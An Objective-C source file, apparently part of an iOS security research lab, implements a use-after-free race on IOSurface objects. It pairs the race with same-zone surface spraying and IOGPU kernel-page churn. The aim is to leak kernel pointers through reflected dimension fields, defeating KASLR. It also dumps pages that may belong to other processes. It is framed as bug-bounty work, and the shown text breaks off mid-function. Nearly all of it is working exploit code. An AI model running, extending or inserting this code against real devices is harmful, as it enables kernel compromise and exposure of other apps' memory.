//
//  P198ZombieFieldReflect.m — zombie IOSurface FIELD-REFLECTION hunt (note 296 §81).
//
//  THE XREF (2026-12-20, out/rc/CHAIN_XREF_INWILD.md): AzozzALFiras
//  iOS-Research reports kread on iOS 27.0.1 via CVE-2026-112477 (the
//  NOTIFIER-registry race) + vm_remap + FIELD REFLECTION: the IOSurface
//  userspace library reads the dimension fields (surfaceID +0x088,
//  allocSize +0x090, width +0x098, height +0xa0, bytesPerRow +0xa8)
//  DIRECTLY from a shared inner-struct mapping — no IOKit call. After the
//  kernel frees the object, a zone refill under that mapping changes what
//  the getters reflect; a KERNEL POINTER landing in a reflected field is
//  the KASLR anchor (their receipt: width 0x40 -> 0xfffffffeebfb7c57).
//  Claim UNCORROBORATED — this probe is the independent test of the
//  recipe's shape against OUR bug.
//
//  OUR bug is the ID-REGISTRY lifetime bug (p193/p194, the bounty card):
//  a zombie object handed back by Lookup with its client mapping still
//  live, backing pages already freed. THIS probe races the SAME p194
//  capture, then instead of only reading the pixel backing it
//  interrogates the HELD zombie through the public getters
//  (GetID/GetAllocSize/GetWidth/GetHeight/GetBytesPerRow/CopyValue)
//  across kernel churn rounds (socket+fileport spray — the p194 S2
//  engine, no own-surface churn that would confound).
//
//  RECEIPT = any reflected field flipping to a kernel-band value
//  (0xfffffe00.. image / 0xffffffe0-ee.. heap / 0xfffffff.. map — the
//  p194_band classifier), logged with before/after. That is the kptr
//  leak — the KASLR prong of the chain. NOT hasKread (kread32 gate).
//  The pixel-mapping scan rides along each round (p194 S2 unchanged).
//
//  v1 is READ-ONLY reflection + the single p194-class marker write for
//  zombie discrimination (the same risk class p194 already self-arms
//  with). The field-WRITE / baseAddr-redirect arm (Azozz phase 2) is
//  v2, behind Documents/p198_arm.txt — PANIC-POSSIBLE.
//
//  One tap per force-quit. Panic = receipt (.ips FIRST).
//
//  SELF-ARMING: the tap is the deliberate act. Documents/p198_noarm.txt
//  reverts to the manual arm law (then p198_arm.txt is required).
//

#import "P198ZombieFieldReflect.h"
#import "LabDeviceProfile.h"
#import "LabLocalTime.h"
#import "P007Board.h"

#import <Foundation/Foundation.h>
#import <dlfcn.h>
#import <fcntl.h>
#import <mach/mach.h>
#import <mach/mach_init.h>
#import <pthread.h>
#import <signal.h>
#import <setjmp.h>
#import <stdatomic.h>
#import <stdlib.h>
#import <string.h>
#import <sys/socket.h>
#import <time.h>
#import <unistd.h>

#define P198_BUILD   @"p198-fieldreflect-v9-knobs-board"
#define P198_ATTEMPTS 3
#define P198_SECONDS  10
#define P198_RACERS    4
#define P198_ROUNDS   12
#define P198_SOCKETS  2048
#define P198_NQ_MAX    300   /* the p197 v3 crash-safety cap */

/* v4: the NQ kernel-page churn (ported from p197/p195 — sel-14 scalar ABI,
   0x1fd/0x1c = exactly one 16K kernel page with a userland RW mapping). */
#define P198_SEL_NQ_CREATE 14
#define P198_NQ_MARK_BASE  0xC980000000000000ull   /* distinct from the 0xC198 surface-magic family */

/* per-thread fault guards (the p194 v4 law: one jmp_buf per racer) */
static __thread sigjmp_buf p198_jmp;
static __thread volatile int p198_in = 0;
static void p198_fault(int sig) {
    if (p198_in) { p198_in = 0; siglongjmp(p198_jmp, sig); }
    signal(sig, SIG_DFL); raise(sig);
}
static void p198_guards(void) {
    signal(SIGTRAP, p198_fault); signal(SIGSEGV, p198_fault);
    signal(SIGBUS, p198_fault);  signal(SIGILL, p198_fault);
}

typedef void *(*p198_create_t)(CFDictionaryRef);
typedef uint32_t (*p198_getid_t)(void *);
typedef void *(*p198_lookup_t)(uint32_t);
typedef void *(*p198_base_t)(void *);
typedef size_t (*p198_sz_t)(void *);
typedef CFTypeRef (*p198_copyval_t)(void *, CFStringRef);
typedef kern_return_t (*p198_fileport_t)(int, mach_port_t *);

static p198_create_t  p198_sfCreate;
static p198_getid_t   p198_sfGetID;
static p198_lookup_t  p198_sfLookup;
static p198_base_t    p198_sfBase;
static p198_sz_t      p198_sfAllocSz, p198_sfW, p198_sfH, p198_sfBPR, p198_sfBPE;
static p198_copyval_t p198_sfCopyVal;
static p198_fileport_t p198_fileport;

/* v4: IOKit for the NQ churn (the p197 ABI port) */
typedef mach_port_t p198_io_service_t;
typedef mach_port_t p198_io_connect_t;
typedef kern_return_t (*p198_ioopen_t)(p198_io_service_t, task_t, uint32_t, p198_io_connect_t *);
typedef kern_return_t (*p198_call_t)(p198_io_connect_t, uint32_t, const uint64_t *, uint32_t,
                                     void *, size_t, void *, uint32_t *, void *, size_t *);
typedef CFDictionaryRef (*p198_match_t)(const char *);
typedef p198_io_service_t (*p198_getsvc_t)(mach_port_t, CFDictionaryRef);
typedef kern_return_t (*p198_objrel_t)(p198_io_service_t);
typedef kern_return_t (*p198_ioclose_t)(p198_io_connect_t);
static p198_match_t   p198_match;
static p198_getsvc_t  p198_getsvc;
static p198_objrel_t  p198_objrel;
static p198_ioclose_t p198_ioclose;
static p198_ioopen_t  p198_ioopen;
static p198_call_t    p198_call;
static mach_port_t   *p198_mainPort;

static CFDictionaryRef p198_surf_dict(void) {
    int32_t w = 64, h = 64, bpe = 4, bpr = w * 4, as = w * h * 4; /* 0x4000 */
    const int32_t vv[5] = { w, h, bpe, bpr, as };
    const void *keys[5] = { CFSTR("IOSurfaceWidth"), CFSTR("IOSurfaceHeight"),
        CFSTR("IOSurfaceBytesPerElement"), CFSTR("IOSurfaceBytesPerRow"),
        CFSTR("IOSurfaceAllocSize") };
    CFNumberRef n[5];
    for (int i = 0; i < 5; i++) n[i] = CFNumberCreate(NULL, kCFNumberSInt32Type, &vv[i]);
    CFDictionaryRef d = CFDictionaryCreate(NULL, keys, (const void **)n, 5,
        &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);
    for (int i = 0; i < 5; i++) CFRelease(n[i]);
    return d;
}

/* v3: VARIED-dimension surface factory — a same-zone refill of the freed
   inner struct is only VISIBLE if the refilling surface's dims differ
   from the captured ones (v2 churned with identical 64x64 surfaces, so a
   refill could never show as a field flip). */
static CFDictionaryRef p198_surf_dict_wh(int32_t w, int32_t h) {
    int32_t bpe = 4, bpr = w * 4, as = w * h * 4;
    const int32_t vv[5] = { w, h, bpe, bpr, as };
    const void *keys[5] = { CFSTR("IOSurfaceWidth"), CFSTR("IOSurfaceHeight"),
        CFSTR("IOSurfaceBytesPerElement"), CFSTR("IOSurfaceBytesPerRow"),
        CFSTR("IOSurfaceAllocSize") };
    CFNumberRef n[5];
    for (int i = 0; i < 5; i++) n[i] = CFNumberCreate(NULL, kCFNumberSInt32Type, &vv[i]);
    CFDictionaryRef d = CFDictionaryCreate(NULL, keys, (const void **)n, 5,
        &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);
    for (int i = 0; i < 5; i++) CFRelease(n[i]);
    return d;
}

static uint64_t p198_magic(uint32_t sid) {
    return 0xC198000000000000ull | (uint64_t)sid | ((uint64_t)sid << 24);
}

#define P198_MARKER 0xD00DCAFEF00D1984ull

/* the p194 band classifier, unchanged */
static int p198_band(uint64_t q) {
    uint64_t hi = q >> 32;
    if (hi == 0xfffffe00) return 1;                                  /* kernel image */
    if (hi >= 0xffffffe0 && hi <= 0xffffffee) return 2;              /* kernel heap */
    if ((q >> 36) == 0xfffffff) return 3;                            /* kernel map */
    return 0;
}

static int p198_rq(volatile uint64_t *p, uint64_t *out) {
    if (sigsetjmp(p198_jmp, 1) == 0) {
        p198_in = 1;
        *out = *p;
        p198_in = 0;
        return 0;
    }
    p198_in = 0;
    return 1;
}

/* the reflected field set — read through the PUBLIC getters only */
struct p198_fields {
    uint32_t id;
    size_t alloc, w, h, bpr, bpe;
};

static void p198_reflect(void *surf, struct p198_fields *f) {
    memset(f, 0, sizeof *f);
    if (p198_sfGetID)    f->id   = p198_sfGetID(surf);
    if (p198_sfAllocSz)  f->alloc = p198_sfAllocSz(surf);
    if (p198_sfW)        f->w    = p198_sfW(surf);
    if (p198_sfH)        f->h    = p198_sfH(surf);
    if (p198_sfBPR)      f->bpr  = p198_sfBPR(surf);
    if (p198_sfBPE)      f->bpe  = p198_sfBPE(surf);
}

static NSString *p198_field_line(const char *tag, struct p198_fields *f) {
    return [NSString stringWithFormat:@"  %-9s id=%-10u alloc=%-8zu w=%-8zu h=%-8zu bpr=%-8zu bpe=%-4zu",
        tag, f->id, f->alloc, f->w, f->h, f->bpr, f->bpe];
}

/* true if any field is a kernel-band value */
static int p198_fields_kptr(struct p198_fields *f, const char **which, uint64_t *val) {
    uint64_t qs[5] = { (uint64_t)f->alloc, (uint64_t)f->w, (uint64_t)f->h,
                       (uint64_t)f->bpr, (uint64_t)f->bpe };
    const char *ns[5] = { "allocSize", "width", "height", "bytesPerRow", "bytesPerElement" };
    for (int i = 0; i < 5; i++) {
        if (qs[i] > 0x10000000ull && p198_band(qs[i])) {
            *which = ns[i]; *val = qs[i];
            return 1;
        }
    }
    return 0;
}

struct p198_shared {
    atomic_bool stop;
    atomic_uint hot_sid;
    atomic_ulong lookups, nulls, intact;
    void *held;
    uint32_t zsid;
    void *zbase;
    uint64_t dump[8];
    uint32_t z_rt;
};

static void *p198_r1(void *u) {
    /* the fetch racer — p194's, with the settle filter, magic updated */
    struct p198_shared *s = (struct p198_shared *)u;
    while (!atomic_load(&s->stop)) {
        uint32_t sid = atomic_load(&s->hot_sid);
        if (!sid) { atomic_fetch_add(&s->nulls, 1); continue; }
        void *f = p198_sfLookup(sid);
        if (!f) { atomic_fetch_add(&s->nulls, 1); continue; }
        atomic_fetch_add(&s->lookups, 1);
        void *fb = p198_sfBase(f);
        uint64_t q0 = 0;
        if (!fb || p198_rq((volatile uint64_t *)fb, &q0) != 0) { CFRelease(f); continue; }
        if (q0 == p198_magic(sid)) { atomic_fetch_add(&s->intact, 1); CFRelease(f); continue; }
        {   /* settle filter: mid-fill recycles self-heal; zombies stay divergent */
            int healed = 0;
            for (int spin = 0; spin < 2000 && !atomic_load(&s->stop); spin++) {
                uint64_t q = 0;
                if (p198_rq((volatile uint64_t *)fb, &q) != 0) break;
                if (q == p198_magic(sid)) { healed = 1; break; }
            }
            if (healed) { atomic_fetch_add(&s->intact, 1); CFRelease(f); continue; }
        }
        volatile uint64_t *w = (volatile uint64_t *)fb;
        for (int k = 0; k < 8; k++) s->dump[k] = w[k];
        s->z_rt = p198_sfGetID ? p198_sfGetID(f) : sid;
        s->zsid = sid; s->zbase = fb; s->held = f;   /* NOT released */
        atomic_store(&s->stop, true);
        return NULL;
    }
    return NULL;
}

static int g_fd198 = -1;   /* unused placeholder for symmetry */

/* v9 (Mind v2): knob globals — set by the tap from p198_knob.txt before
   the threads start; r2's dead-id gap and r4's batch size are the arms. */
static uint32_t g_p198_r2gap = 2000;
static uint32_t g_p198_nqmax = P198_NQ_MAX;

static void *p198_r2(void *u) {
    struct p198_shared *s = (struct p198_shared *)u;
    CFDictionaryRef d = p198_surf_dict();
    while (!atomic_load(&s->stop)) {
        void *v = p198_sfCreate(d);
        if (!v) continue;
        uint32_t sid = p198_sfGetID(v);
        void *b = p198_sfBase(v);
        if (b) {
            volatile uint64_t *w = (volatile uint64_t *)b;
            uint64_t m = p198_magic(sid);
            for (int k = 0; k < 8; k++) w[k] = m;
        }
        if (sid) atomic_store(&s->hot_sid, sid);
        CFRelease(v);
        /* v8: the DEAD-ID GAP WIDENER. Without this, R2's next create
           immediately re-takes the freed id and the racer can never land
           in the dangling-entry window. The gap is a Mind-v2 ARM knob
           (p198_knob.txt: r2gap=N) — 2ms default, 10ms the widened roll. */
        usleep(g_p198_r2gap);
    }
    if (d) CFRelease(d);
    return NULL;
}

/* v3: the SAME-ZONE churn thread. The v2 device law (5 taps, 12 rounds
   each, zero field flips): socket+fileport churn can NEVER refill an
   IOSurface kalloc_type zone — the freed inner struct lives there, and
   kalloc_type zones are type-isolated, so only NEW IOSURFACE OBJECTS can
   re-take the slot. Azozz's recipe needed a same-zone sprayer for the
   same reason. This thread keeps creating VARIED-dimension surfaces
   during S2 so a refill is VISIBLE (dims flip on the held zombie); a
   pointer-bearing refill shows as a kernel-band field (the kptr). */
struct p198_churn_shared { atomic_bool stop; _Atomic uint64_t made; };
static void *p198_r3(void *u) {
    struct p198_churn_shared *cs = (struct p198_churn_shared *)u;
    static const int32_t dims[][2] = {
        {96,64},{64,96},{128,128},{160,96},{96,160},{192,64},{64,192},{64,64}
    };
    const int ND = (int)(sizeof dims / sizeof dims[0]);
    int i = 0;
    while (!atomic_load(&cs->stop)) {
        CFDictionaryRef d = p198_surf_dict_wh(dims[i][0], dims[i][1]);
        i = (i + 1) % ND;
        void *v = p198_sfCreate(d);
        if (d) CFRelease(d);
        if (!v) { usleep(500); continue; }
        void *b = p198_sfBase(v);
        if (b) {
            uint32_t sid = p198_sfGetID(v);
            volatile uint64_t *w = (volatile uint64_t *)b;
            uint64_t m = p198_magic(sid);
            for (int k = 0; k < 8; k++) w[k] = m;
        }
        atomic_fetch_add(&cs->made, 1);
        CFRelease(v);
    }
    return NULL;
}

/* v8: the NQ kernel-page churn, RUNNING FROM S1 (the critical fix).
   The syslog-era analysis: a capturable zombie (Z3) needs the freed
   PIXEL pages re-taken by an allocation that does NOT re-take the id —
   and during S1 the only competing allocations were R2's own creates
   (which take the id too -> live recycle, the class we kept catching).
   NQ data-queue pages are exactly the right competitor: kernel-side
   16K pages that never touch the id registry.
   ROTATION-HOLD design: two connections; when a batch completes, the
   PREVIOUS batch's connection stays open (its 300 pages HELD and live)
   while the new batch churns. The held batch gives the capture-time
   nonce scan a live pool. Marks encode batch+seq so a rebind names its
   tenant. r4 closes both connections on every exit path. */
struct p198_nq_shared {
    atomic_bool stop;
    _Atomic uint64_t made, fail, batches;
    /* held-batch bookkeeping (written by r4, read by the tap's nonce scan) */
    _Atomic uint64_t heldBatch, heldLo, heldHi;
    _Atomic int heldCount;
    uint64_t heldMaps[P198_NQ_MAX];
};
static void *p198_r4(void *u) {
    struct p198_nq_shared *ns = (struct p198_nq_shared *)u;
    if (!p198_getsvc || !p198_ioopen || !p198_call || !p198_ioclose) return NULL;
    p198_io_connect_t heldUc = 0;
    uint64_t gseq = 0;   /* global create counter (monotonic across batches) */
    while (!atomic_load(&ns->stop)) {
        p198_io_service_t svc = p198_getsvc(*p198_mainPort, p198_match("IOGPU"));
        p198_io_connect_t uc = 0;
        if (!svc || p198_ioopen(svc, mach_task_self_, 1, &uc) != 0 || !uc) {
            if (svc) p198_objrel(svc);
            atomic_fetch_add(&ns->fail, 1);
            usleep(50000);
            continue;
        }
        p198_objrel(svc);
        uint64_t batchId = atomic_load(&ns->batches);
        uint64_t bLo = gseq, local = 0;
        uint64_t maps[P198_NQ_MAX];
        uint32_t nqCap = g_p198_nqmax < P198_NQ_MAX ? g_p198_nqmax : P198_NQ_MAX;
        while (!atomic_load(&ns->stop) && local < nqCap) {
            uint64_t in[2] = { 0x1fd, 0x1c };
            struct { uint64_t mem; uint32_t id; uint32_t pad; } out;
            size_t osz = sizeof out;
            memset(&out,0, sizeof out);
            if (p198_call(uc, P198_SEL_NQ_CREATE, in, 2, NULL, 0, NULL, NULL, &out, &osz) != 0 || !out.mem) {
                atomic_fetch_add(&ns->fail, 1);
                usleep(2000);
                continue;
            }
            volatile uint64_t *w = (volatile uint64_t *)(uintptr_t)out.mem;
            uint64_t mark = P198_NQ_MARK_BASE | ((batchId & 0xffffull) << 16) | (local & 0xffffull);
            w[0x100 / 8] = mark;
            w[0x800 / 8] = mark;
            maps[local] = out.mem;
            local++; gseq++;
            atomic_fetch_add(&ns->made, 1);
        }
        if (local == 0) { p198_ioclose(uc); break; }   /* stopped mid-open: nothing to hold */
        /* rotate: drop the old held batch, promote this one */
        if (heldUc) p198_ioclose(heldUc);
        heldUc = uc;
        atomic_store(&ns->heldBatch, batchId);
        atomic_store(&ns->heldLo, bLo);
        atomic_store(&ns->heldHi, gseq - 1);
        atomic_store(&ns->heldCount, (int)local);
        memcpy(ns->heldMaps, maps, local * sizeof maps[0]);
        atomic_fetch_add(&ns->batches, 1);
    }
    if (heldUc) p198_ioclose(heldUc);
    atomic_store(&ns->heldCount, 0);
    return NULL;
}

@implementation P198ZombieFieldReflect

+ (NSString *)tap {
    NSMutableString *log = [NSMutableString string];
    NSString *docs = NSSearchPathForDirectoriesInDomains(
        NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
    NSString *logPath = [docs stringByAppendingPathComponent:@"p198_fieldreflect_log.txt"];
    int lfd = open(logPath.UTF8String, O_CREAT | O_WRONLY | O_TRUNC, 0644);
    void (^L)(NSString *) = ^(NSString *s) {
        [log appendString:s]; [log appendString:@"\n"];
        if (lfd >= 0) { const char *c = s.UTF8String; write(lfd, c, strlen(c)); write(lfd, "\n", 1); fcntl(lfd, F_FULLFSYNC); }
    };
    p198_guards();

    L([NSString stringWithFormat:@"=== p198 session %@ BUILD %@ ===",
       LabLocalMilitaryNow() ?: @"?", P198_BUILD]);
    L([NSString stringWithFormat:@"machine %@  os %@", [LabDeviceProfile machine] ?: @"?",
       [LabDeviceProfile osversion] ?: @"?"]);
    L(@"FIELD-REFLECTION HUNT (the 112477-xref recipe against OUR id-registry zombie): "
      @"capture a divergent fetch under race, confirm the zombie with one marker write, "
      @"then interrogate the held object through the public getters across kernel churn. "
      @"A dimension field flipping to a kernel-band value = the kptr leak (KASLR prong). "
      @"NOT hasKread (kread32 gate). The field-WRITE arm is v2, behind p198_arm.txt.");
    L(@"[!] Same death classes as p194: kernel panic (receipt, .ips first) and the "
      @"UNCATCHABLE CODESIGNING kill on a decommitted freed page. One tap per force-quit.");

    NSString *killPath = [docs stringByAppendingPathComponent:@"p198_noarm.txt"];
    if ([[NSFileManager defaultManager] fileExistsAtPath:killPath]) {
        NSString *armFile = [docs stringByAppendingPathComponent:@"p198_arm.txt"];
        if (![[NSFileManager defaultManager] fileExistsAtPath:armFile]) {
            L(@"[arm] kill switch present and no p198_arm.txt — MANUAL ARM LAW: "
              @"create Documents/p198_arm.txt and re-tap.");
            if (lfd >= 0) { fcntl(lfd, F_FULLFSYNC); close(lfd); }
            return log;
        }
    }
    L(@"[arm] SELF-ARMED (kill switch p198_noarm.txt absent — the tap is the deliberate act).");

    p198_sfCreate  = (p198_create_t)dlsym(RTLD_DEFAULT, "IOSurfaceCreate");
    p198_sfGetID   = (p198_getid_t)dlsym(RTLD_DEFAULT, "IOSurfaceGetID");
    p198_sfLookup  = (p198_lookup_t)dlsym(RTLD_DEFAULT, "IOSurfaceLookup");
    p198_sfBase    = (p198_base_t)dlsym(RTLD_DEFAULT, "IOSurfaceGetBaseAddress");
    p198_sfAllocSz = (p198_sz_t)dlsym(RTLD_DEFAULT, "IOSurfaceGetAllocSize");
    p198_sfW       = (p198_sz_t)dlsym(RTLD_DEFAULT, "IOSurfaceGetWidth");
    p198_sfH       = (p198_sz_t)dlsym(RTLD_DEFAULT, "IOSurfaceGetHeight");
    p198_sfBPR     = (p198_sz_t)dlsym(RTLD_DEFAULT, "IOSurfaceGetBytesPerRow");
    p198_sfBPE     = (p198_sz_t)dlsym(RTLD_DEFAULT, "IOSurfaceGetBytesPerElement");
    p198_sfCopyVal = (p198_copyval_t)dlsym(RTLD_DEFAULT, "IOSurfaceCopyValue");
    p198_fileport  = (p198_fileport_t)dlsym(RTLD_DEFAULT, "fileport_makeport");
    void *iokit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_LAZY);
    p198_match   = (p198_match_t)dlsym(iokit, "IOServiceMatching");
    p198_getsvc  = (p198_getsvc_t)dlsym(iokit, "IOServiceGetMatchingService");
    p198_objrel  = (p198_objrel_t)dlsym(iokit, "IOObjectRelease");
    p198_ioclose = (p198_ioclose_t)dlsym(iokit, "IOServiceClose");
    p198_ioopen  = (p198_ioopen_t)dlsym(iokit, "IOServiceOpen");
    p198_call    = (p198_call_t)dlsym(iokit, "IOConnectCallMethod");
    p198_mainPort = (mach_port_t *)dlsym(iokit, "kIOMainPortDefault");
    if (!p198_mainPort) p198_mainPort = (mach_port_t *)dlsym(iokit, "kIOMasterPortDefault");
    L([NSString stringWithFormat:@"dlsym: create=%d getid=%d lookup=%d base=%d alloc=%d w=%d h=%d bpr=%d bpe=%d copyval=%d fileport=%d iokit=%d",
        p198_sfCreate != NULL, p198_sfGetID != NULL, p198_sfLookup != NULL, p198_sfBase != NULL,
        p198_sfAllocSz != NULL, p198_sfW != NULL, p198_sfH != NULL, p198_sfBPR != NULL,
        p198_sfBPE != NULL, p198_sfCopyVal != NULL, p198_fileport != NULL,
        (p198_match && p198_getsvc && p198_ioopen && p198_call) ? 1 : 0]);
    if (!p198_sfCreate || !p198_sfGetID || !p198_sfLookup || !p198_sfBase) {
        L(@"STOP: symbol resolution failed");
        if (lfd >= 0) { fcntl(lfd, F_FULLFSYNC); close(lfd); }
        return log;
    }

    /* v3 control: CopyValue on a KNOWN-HEALTHY surface. The v2 taps showed
       CopyValue(zombie) = nil on every capture — without a control that
       was uninterpretable (library quirk vs dead-object signal). */
    if (p198_sfCopyVal) {
        CFDictionaryRef hd = p198_surf_dict();
        void *hv = p198_sfCreate(hd);
        if (hd) CFRelease(hd);
        if (hv) {
            CFTypeRef v = p198_sfCopyVal(hv, CFSTR("IOSurfaceAllocSize"));
            L([NSString stringWithFormat:@"CopyValue control (healthy surface) -> %@",
               v ? ((__bridge NSString *)v) : @"(nil)"]);
            if (v) CFRelease(v);
            CFRelease(hv);
        } else {
            L(@"CopyValue control: healthy surface creation FAILED — control inconclusive");
        }
    }

    /* v9 (Mind v2): KNOB FILE = the bandit ARM. Documents/p198_knob.txt with
       lines like 'r2gap=10000' / 'nqmax=200' / 'racers=6' overrides the
       compile-time constants and the tap LOGS WHICH ARM RAN — so the learn
       journal can compare arms across taps (the dead-id gap and the NQ
       batch size are the two highest-signal knobs on this lane). */
    uint32_t knobR2Gap = 2000, knobNqMax = P198_NQ_MAX, knobRacers = P198_RACERS;
    {
        NSString *kp = [docs stringByAppendingPathComponent:@"p198_knob.txt"];
        NSString *kt = [NSString stringWithContentsOfFile:kp encoding:NSUTF8StringEncoding error:nil];
        for (NSString *line in [kt componentsSeparatedByCharactersInSet:[NSCharacterSet newlineCharacterSet]]) {
            NSArray *kv = [line componentsSeparatedByString:@"="];
            if (kv.count != 2) continue;
            NSString *k = [kv[0] stringByTrimmingCharactersInSet:[NSCharacterSet whitespaceCharacterSet]];
            NSString *v = [kv[1] stringByTrimmingCharactersInSet:[NSCharacterSet whitespaceCharacterSet]];
            if ([k isEqualToString:@"r2gap"]) knobR2Gap = (uint32_t)strtoul(v.UTF8String, NULL, 0);
            else if ([k isEqualToString:@"nqmax"]) knobNqMax = (uint32_t)strtoul(v.UTF8String, NULL, 0);
            else if ([k isEqualToString:@"racers"]) knobRacers = (uint32_t)strtoul(v.UTF8String, NULL, 0);
        }
        g_p198_r2gap = knobR2Gap;
        g_p198_nqmax = knobNqMax;
        L([NSString stringWithFormat:@"[arm] p198_knob: r2gap=%u nqmax=%u racers=%u %@",
           knobR2Gap, knobNqMax, knobRacers, kt.length ? @"(from file)" : @"(defaults — the knob file is absent)"]);
    }

    /* ---- v8: the NQ churn starts BEFORE S1 and runs the whole tap ----
       (the critical fix: capturable zombies need kernel-page competition
       DURING the race, not just after capture) */
    struct p198_nq_shared ns;
    memset(&ns, 0, sizeof ns);
    atomic_store(&ns.stop, false);
    pthread_t tnq;
    pthread_attr_t na;
    pthread_attr_init(&na);
    pthread_attr_set_qos_class_np(&na, QOS_CLASS_USER_INITIATED, 0);
    pthread_create(&tnq, &na, p198_r4, &ns);

    /* ---- S1: capture + discriminate (p194's race, up to P198_ATTEMPTS) ---- */
    void *zombie = NULL; uint32_t zsid = 0; void *zbase = NULL;
    struct p198_fields cap = {0};
    for (int att = 0; att < P198_ATTEMPTS && !zombie; att++) {
        struct p198_shared *sh = calloc(1, sizeof *sh);
        atomic_store(&sh->stop, false);
        L([NSString stringWithFormat:@"--- S1 attempt %d/%d: threaded race, %d s ---",
           att + 1, P198_ATTEMPTS, P198_SECONDS]);
        pthread_t t1[P198_RACERS], t2, t3;
        pthread_attr_t ra, ca;
        pthread_attr_init(&ra);
        pthread_attr_set_qos_class_np(&ra, QOS_CLASS_UTILITY, 0);
        pthread_attr_init(&ca);
        pthread_attr_set_qos_class_np(&ca, QOS_CLASS_USER_INITIATED, 0);
        for (int i = 0; i < P198_RACERS; i++) pthread_create(&t1[i], &ra, p198_r1, sh);
        pthread_create(&t2, &ca, p198_r2, sh);
        pthread_create(&t3, &ca, p198_r2, sh);
        time_t deadline = time(NULL) + P198_SECONDS;
        while (time(NULL) < deadline && !atomic_load(&sh->stop)) usleep(20000);
        atomic_store(&sh->stop, true);
        for (int i = 0; i < P198_RACERS; i++) pthread_join(t1[i], NULL);
        pthread_join(t2, NULL); pthread_join(t3, NULL);
        L([NSString stringWithFormat:@"  racer: lookups=%llu nulls=%llu intact=%llu captured=%s",
           (unsigned long long)atomic_load(&sh->lookups),
           (unsigned long long)atomic_load(&sh->nulls),
           (unsigned long long)atomic_load(&sh->intact),
           sh->held ? "YES" : "no"]);
        if (!sh->held) { free(sh); continue; }

        void *f = sh->held;
        uint32_t sid = sh->zsid;
        void *fb = sh->zbase;
        free(sh);
        /* v2 DISCRIMINATOR REDESIGN. The v1 runs (5 taps, 4 captures, ALL
           classified "same-object recycle" and discarded) exposed the marker
           discriminator's blind spot: marker-visible-at-same-base is
           AMBIGUOUS. It is either (a) a new live surface recycled into the
           id+VA slot — or (b) THE ZOMBIE ITSELF re-fetched through the
           dangling registry entry at the same stale VA (both reads hit the
           same address, so the marker is visible in both cases). The getters
           cannot separate them either: a freed zombie's inner struct still
           reflects the stale 64x64 dims of its own dead object.
           => v2 KEEPS EVERY capture and lets S2 decide: a LIVE surface's
           reflected fields never change under socket churn; a zombie's
           freed inner-struct memory gets refilled and the fields FLIP.
           Field-flip-under-churn = zombie receipt; kernel-band flip = kptr. */
        volatile uint64_t *w = (volatile uint64_t *)fb;
        *w = P198_MARKER;
        __sync_synchronize();
        void *f2 = p198_sfLookup(sid);
        uint64_t q2 = 0; int live = 0; void *b2 = NULL;
        struct p198_fields f2f = {0};
        int have_f2f = 0;
        if (f2) {
            b2 = p198_sfBase(f2);
            if (b2 && p198_rq((volatile uint64_t *)b2, &q2) == 0 && q2 == P198_MARKER)
                live = 1;
            p198_reflect(f2, &f2f);
            have_f2f = 1;
        }
        if (!f2) {
            L([NSString stringWithFormat:@"  fresh Lookup(sid=%u) = NULL — marker invisible: "
               @"the classic zombie shape (is-alive gate holds the dead id). HELD.", sid]);
        } else if (live && b2 == fb) {
            L([NSString stringWithFormat:@"  marker visible at SAME base %p — AMBIGUOUS (new-live-recycle "
               @"or zombie-refetch; S2 field-flip will decide). HELD.", fb]);
            if (have_f2f)
                L([p198_field_line("fresh", &f2f) stringByAppendingString:@"   (fresh-lookup fields)"]);
        } else if (live && b2 != fb) {
            L([NSString stringWithFormat:@"  REBIND geometry: marker written through %p visible at a "
               @"DIFFERENT object's base %p — two objects, one physical page. HELD.", fb, b2]);
        } else {
            L([NSString stringWithFormat:@"  fresh lookup returned an object whose base does not show "
               @"the marker — marker landed in freed pages. HELD. (sid=%u)", sid]);
        }
        /* a fresh lookup with plausible-but-foreign dims = ANOTHER TASK's live
           surface under our id: the cross-process object-access receipt. */
        /* v4 honesty fix (23F77 12/25 22:42 receipt decode): q2 == P198_MARKER
           means OUR OWN marker written at *w above is STILL VISIBLE in b2 — that
           is our own buffer/rebind, never another task's live surface proof.
           Old code hit this branch when f2f dims differed and printed
           FOREIGN-LIVE RECYCLE + a dump whose first qword was P198_MARKER. */
        if (q2 == P198_MARKER) {
            L([NSString stringWithFormat:@"  SELF-MARKER CHECK: fresh-lookup base shows OUR P198_MARKER — own shared/recycled buffer (not foreign-live). dims w=%lu h=%lu bpr=%lu", (unsigned long)f2f.w, (unsigned long)f2f.h, (unsigned long)f2f.bpr]);
        } else if (have_f2f && (f2f.w != 64 || f2f.h != 64 || f2f.bpr != 256 || f2f.alloc != 16384)
            && f2f.w <= 16384 && f2f.h <= 16384 && f2f.bpr <= 0x10000 && f2f.alloc <= 0x10000000ull) {
            L(@"  *** FOREIGN-LIVE RECYCLE: fresh lookup reflects dims that are NOT ours — "
              @"another task's surface is reachable under our id. Proof dump: ***");
            if (b2) {
                uint64_t wide[64];
                volatile uint64_t *wp = (volatile uint64_t *)b2;
                for (int k = 0; k < 64; k++) wide[k] = wp[k];
                for (int k = 0; k < 64; k += 4)
                    L([NSString stringWithFormat:@"    +0x%03x  %016llx %016llx %016llx %016llx",
                       k * 8, (unsigned long long)wide[k], (unsigned long long)wide[k+1],
                       (unsigned long long)wide[k+2], (unsigned long long)wide[k+3]]);
                NSString *side = [docs stringByAppendingPathComponent:
                    [NSString stringWithFormat:@"p198_foreign_%u.bin", sid]];
                int sfd = open(side.UTF8String, O_CREAT | O_WRONLY | O_TRUNC, 0644);
                if (sfd >= 0) {
                    ssize_t wr = write(sfd, b2, 0x4000);
                    fcntl(sfd, F_FULLFSYNC); close(sfd);
                    L([NSString stringWithFormat:@"  full 0x4000 page -> Documents/p198_foreign_%u.bin (%ld bytes)",
                       sid, (long)wr]);
                }
            }
            /* v9: BOARD RECEIPT — every foreign exhibit lands in the ledger
               with its artifact cross-reference (the report assembly reads
               the board, not the logs). */
            [[P007Board shared] recordReceipt:@"foreign_capture"
                                       detail:[NSString stringWithFormat:@"sid=%u w=%zu h=%zu alloc=%zu bpe=%zu",
                                               f2f.w, f2f.h, f2f.alloc, f2f.bpe]
                                      artifact:[NSString stringWithFormat:@"p198_foreign_%u.bin", sid]
                                       source:@"p198"];
        }
        if (f2) CFRelease(f2);

